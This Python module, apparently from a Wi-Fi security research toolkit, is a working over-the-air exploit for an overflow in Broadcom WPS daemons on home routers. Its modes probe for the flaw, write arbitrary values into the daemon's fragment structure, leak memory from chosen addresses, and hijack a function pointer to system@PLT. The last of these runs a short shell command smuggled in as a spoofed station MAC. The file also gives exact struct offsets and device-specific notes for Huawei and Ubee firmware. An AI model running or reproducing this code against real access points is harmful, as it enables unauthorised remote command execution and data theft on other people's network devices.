"""WPSplinter live carrier — drives the corrected frames through wifit3's 802.11 stack.

Frame semantics come from Broadcom ap_eap_sm.c 279189 (see research/wpsplinter):

  process_frag: eap_msg+16 -> frags_received[total_received], length
  EAP-length-16, gated only by the attacker's own LF total. Tail offsets from
  frags_received: 0x800 total_bytes, 0x804 total_received, 0x808 next_frag,
  0x80C frag_size, 0x81C last_sent, 0x838 send_data.

  With MF set, sendFACK() -> sendEapol() -> send_data(msg_to_send, 32).
  sendEapol writes sta_mac into msg_to_send[0..5] first, so a station MAC of
  ≤6 printable bytes ending in ';#' is the command that the hijacked
  send_data (system@PLT) receives on ARM.

Modes
  cap   12-byte LF|MF fragment; FRAG_ACK = pre-2018 copy path, EAP-Failure or
        deauth = patched (or not wps_monitor)
  arm   station MAC carries the command, send_data <- system@PLT, MF sends the
        FRAG_ACK through the hijacked pointer
  leak  next_frag_to_send/frag_size steer sendNextFrag; the follow-up
        WPS_FRAG_ACK makes the AP send `frag_size` bytes from the pointer
  write arbitrary 32-bit field writes for the in-struct calibration rung
"""
from __future__ import annotations

import logging
import time
from dataclasses import dataclass, field
from typing import Optional

from wifit3.campaigns.auth_assoc import Association, WlanTransport, build_client_leaving
from wifit3.campaigns.probe.broadcom_wps import enter_wps, next_event
from wifit3.dot11 import str_to_mac
from wifit3.dot11.wsc import messages as M
from wifit3.dot11.wsc.assoc_ie import WPS_REQ_ENROLLEE, wps_assoc_ie

log = logging.getLogger("wpsplinter")

WPS_HDR_LEN = 14
LF_OFFSET = 2
FRAG_MAX = 1398
COMPLETION_SETTLE = 0.15

FIELD = {
    "total_bytes_to_recv": 0x800,
    "total_received": 0x804,
    "next_frag_to_send": 0x808,
    "frag_size": 0x80C,
    "flags": 0x818,
    "last_sent": 0x81C,
    "parse_msg": 0x834,
    "send_data": 0x838,
    "eap_frag_threshold": 0x83C,
}


def _u32(v: int) -> bytes:
    # Ubee CGA2121E userland is big-endian MIPS32; pass False for ARM little-endian.
    return (v & 0xFFFFFFFF).to_bytes(4, "big")


def _wsc(eap_id: int, payload: bytes, opcode: int = M.WSC_MSG,
         declared: Optional[int] = None, mf: bool = False) -> bytes:
    eap_id &= 0xFF
    flags = (M.WSC_FLAG_MORE_FRAGMENTS if mf else 0) | \
            (M.WSC_FLAG_LENGTH_FIELD if declared is not None else 0)
    body = (bytes([M.EAP_TYPE_EXPANDED]) + M.WFA_VENDOR_ID + M.WFA_VENDOR_TYPE_SIMPLECONFIG
            + bytes([opcode, flags])
            + (declared.to_bytes(2, "big") if declared is not None else b"")
            + payload)
    return M._eapol_eap(M.EAP_RESPONSE, eap_id, body)


def overflow_payload(writes: dict, filler: int = 0x41) -> bytes:
    end = max(off + len(v) for off, v in writes.items())
    if min(writes) < WPS_HDR_LEN:
        raise ValueError("writes below the header copy are unreachable")
    payload = bytearray([filler]) * (end - WPS_HDR_LEN)
    for off, val in writes.items():
        payload[off - WPS_HDR_LEN:off - WPS_HDR_LEN + len(val)] = val
    return bytes(payload)


def overflow_frame(eap_id: int, writes: dict, filler: int = 0x41, mf: bool = True) -> bytes:
    return _wsc(eap_id, overflow_payload(writes, filler), declared=0xFFFF, mf=mf)


def cap_frame(eap_id: int, declared: int = 0xFFFF) -> bytes:
    """12-byte MF|LF fragment; FRAG_ACK proves the pre-2018 copy path answered.

    ``declared`` matters on builds that cap the announced total. Huawei's
    SPC115 rejects any declared total above 0x800 *before* storing it
    (``cmp r0, #0x800`` at 0x2B040 in wps_monitor), so the usual 0xFFFF probe
    returns EAP-Failure on a device that is in fact vulnerable. Use 0x800 for
    that family; 0xFFFF is correct for uncapped builds.
    """
    return _wsc(eap_id, b"\x00" * 12, declared=declared, mf=True)


def fack_frame(eap_id: int) -> bytes:
    return _wsc(eap_id, b"", opcode=M.WSC_FRAG_ACK)


def command_mac(cmd: str) -> str:
    raw = cmd.encode("latin-1")
    if len(raw) > 6:
        raise ValueError(f"command must fit in 6 bytes, got {len(raw)}")
    mac = bytearray(raw.ljust(6, b"\x00"))
    if mac[0] & 1:
        raise ValueError(f"first byte 0x{mac[0]:02x} is multicast")
    if mac in (b"\x00" * 6, b"\xff" * 6):
        raise ValueError("invalid station MAC")
    return ":".join("%02x" % b for b in mac)


async def _await_eap(transport, wait: float, accept):
    deadline = time.monotonic() + wait
    while (remaining := deadline - time.monotonic()) > 0:
        ev = await next_event(transport, min(0.5, remaining))
        if ev is None:
            continue
        if getattr(ev, "leave_frame", 0):
            return ev
        if ev.eap is not None and accept(ev.eap):
            return ev
    return None


async def _await_fack(transport, eap_id: int, wait: float):
    expected = (eap_id + 1) & 0xFF
    return await _await_eap(transport, wait, lambda e:
        e.eap_code == M.EAP_REQUEST and e.eap_id == expected
        and e.wsc_opcode == M.WSC_FRAG_ACK and not e.raw_wsc_attrs)


async def _await_completion(transport, eap_id: int, wait: float):
    """Wait for the daemon's reaction to a final (non-MF) fragment.

    Returns ``(event, dropped)``. Silence with ``dropped=False`` is success:
    process_sta_msg() zeroes both totals before wps_processMsg(), and the
    garbage message makes it return WPS_CONT with no send on this build. A
    FACK retransmitted at ``eap_id`` means our fragment never arrived and the
    caller must resend at the same id.
    """
    expected = eap_id & 0xFF
    deadline = time.monotonic() + wait
    request = None
    dropped = False
    settle_deadline = 0.0
    while True:
        now = time.monotonic()
        if now >= deadline:
            return request, dropped
        timeout = deadline - now
        if request is not None:
            if now >= settle_deadline:
                return request, dropped
            timeout = min(timeout, settle_deadline - now)
        ev = await next_event(transport, min(0.5, timeout))
        if ev is None:
            continue
        if getattr(ev, "leave_frame", 0):
            return ev, dropped
        if ev.eap is None:
            continue
        if ev.eap.eap_code == M.EAP_REQUEST \
                and ev.eap.wsc_opcode == M.WSC_FRAG_ACK \
                and ev.eap.eap_id == expected:
            dropped = True
            continue
        if ev.eap.eap_id != expected:
            continue
        if ev.eap.eap_code == M.EAP_FAILURE:
            return ev, dropped
        if ev.eap.eap_code == M.EAP_REQUEST \
                and ev.eap.wsc_opcode in (M.WSC_START, M.WSC_MSG):
            request = ev
            settle_deadline = time.monotonic() + COMPLETION_SETTLE


async def _await_leak(transport, eap_id: int, length: int, wait: float):
    expected = (eap_id + 1) & 0xFF
    return await _await_eap(transport, wait, lambda e:
        e.eap_code == M.EAP_REQUEST and e.eap_id == expected
        and len(e.raw_wsc_attrs) == length)


@dataclass
class Result:
    mode: str
    assoc: bool = False
    eap_id: Optional[int] = None
    frames_sent: int = 0
    reply: str = ""
    leaked: bytes = b""
    extra: dict = field(default_factory=dict)


async def fire(iface, ap, mode: str = "cap", *, cmd: str = "ls;#",
               system_plt: Optional[int] = None, next_frag: Optional[int] = None,
               advance: int = FRAG_MAX, frag_size: int = FRAG_MAX,
               writes: Optional[dict[int, bytes]] = None, write_mf: bool = True,
               cap_declared: int = 0xFFFF,
               wait: float = 5.0) -> Result:
    if mode not in {"cap", "write", "arm", "leak"}:
        raise ValueError(mode)
    if mode == "arm" and system_plt is None:
        raise ValueError("arm mode needs system_plt")
    if mode == "write" and not writes:
        raise ValueError("write mode needs writes")
    if mode == "leak":
        if next_frag is None:
            raise ValueError("leak mode needs next_frag")
        if not 1 <= advance <= FRAG_MAX or not 1 <= frag_size <= advance:
            raise ValueError("leak requires 1 <= frag_size <= advance <= 1398")
        if next_frag < advance or next_frag + frag_size > 0x100000000:
            raise ValueError("leak range exceeds the 32-bit target address space")

    bssid = str_to_mac(ap.bssid.lower())
    our_mac_str = command_mac(cmd) if mode == "arm" else None
    await iface.set_channel(ap.channel)
    fake_mac = await iface.set_fake_mac(our_mac_str, bssid)
    if fake_mac is None:
        raise RuntimeError(f"{iface.name}: adapter cannot active-monitor")
    our_mac = str_to_mac(fake_mac)

    transport = WlanTransport(iface, bssid, our_mac)
    assoc = Association(iface, ap.bssid.lower(), ap.ssid or "", ap.channel, our_mac=our_mac,
                        assoc_trailer_ies=wps_assoc_ie(WPS_REQ_ENROLLEE, False))
    result = Result(mode=mode)

    async def send(payload_1x: bytes) -> None:
        await transport.send_no_wait(M.build_data_frame(bssid, our_mac, bssid, payload_1x))
        result.frames_sent += 1

    async def send_overflow(field_writes, final_mf, eap_id):
        """Send the write chain; returns ``(last_event, settled)``.

        ``settled`` is True when the final fragment reached the daemon: either
        it answered (request/failure) or the completion was silent, which is
        the measured success case. A FACK retransmitted at the final id means
        the fragment was dropped, so it is resent at the same id up to twice.
        """
        payload = overflow_payload(field_writes)
        chunks = [payload[o:o + FRAG_MAX] for o in range(0, len(payload), FRAG_MAX)]
        result.extra["fragments"] = [len(chunk) for chunk in chunks]
        current_id = eap_id
        ev = None
        for index, chunk in enumerate(chunks):
            more = index < len(chunks) - 1 or final_mf
            declared = 0xFFFF if index == 0 else None
            await send(_wsc(current_id, chunk, declared=declared, mf=more))
            if more:
                ev = await _await_fack(transport, current_id, wait)
                if ev is None or ev.eap is None:
                    return ev, False
                current_id = ev.eap.eap_id
                continue
            for _ in range(2):
                done, dropped = await _await_completion(transport, current_id, wait)
                if dropped and done is None:
                    await send(_wsc(current_id, chunk, declared=declared, mf=False))
                    continue
                return done, True
            return None, False
        return ev, True

    assoc.start()
    transport.start()
    try:
        if not await assoc.associate():
            result.reply = f"assoc failed: {assoc.fail_reason}"
            return result
        result.assoc = True

        _identity_id, wsc_start_id, early = await enter_wps(transport, send)
        if early is not None:
            result.reply = f"AP ended WPS early: {early.describe()}"
            return result
        if wsc_start_id is None:
            result.reply = "no WSC_START"
            return result
        eap_id = wsc_start_id
        result.eap_id = eap_id

        if mode == "cap":
            await send(cap_frame(eap_id, cap_declared))
            fack_id = (eap_id + 1) & 0xFF
            ev = await _await_eap(transport, wait, lambda e:
                (e.is_eap_failure and e.eap_id in (eap_id, fack_id))
                or (e.eap_code == M.EAP_REQUEST and e.eap_id == fack_id
                    and e.wsc_opcode == M.WSC_FRAG_ACK and not e.raw_wsc_attrs))
            result.reply = ev.describe() if ev else "silence"
            return result

        if mode == "write":
            result.extra["writes"] = {f"0x{off:x}": val.hex() for off, val in writes.items()}
            result.extra["mf"] = write_mf
            ev, settled = await send_overflow(writes, write_mf, eap_id)
            if ev is not None:
                result.reply = ev.describe()
            elif settled:
                result.reply = "write landed (silent completion)"
            else:
                result.reply = "final fragment dropped; write not confirmed"
            return result

        if mode == "arm":
            ev, _ = await send_overflow({FIELD["send_data"]: _u32(system_plt)}, True, eap_id)
            result.reply = ev.describe() if ev else "silence (possible panic/reboot)"
            return result

        writes = {FIELD["next_frag_to_send"]: _u32(next_frag - advance),
                  FIELD["frag_size"]: _u32(advance + frag_size)}
        ack, _ = await send_overflow(writes, True, eap_id)
        if ack is None or ack.eap is None:
            result.reply = ack.describe() if ack else "no FRAG_ACK after overflow"
            return result
        await send(fack_frame(ack.eap.eap_id))
        ev = await _await_leak(transport, ack.eap.eap_id, frag_size, wait)
        if ev is None or ev.eap is None:
            result.reply = ev.describe() if ev else "silence after FRAG_ACK"
            return result
        result.leaked = bytes(ev.eap.raw_wsc_attrs)
        result.reply = f"{len(result.leaked)} bytes from 0x{next_frag:x}"
        return result
    finally:
        try:
            await iface.send_no_wait(build_client_leaving(bssid, our_mac))
        finally:
            transport.stop()
            assoc.stop()
            await iface.clear_fake_mac()
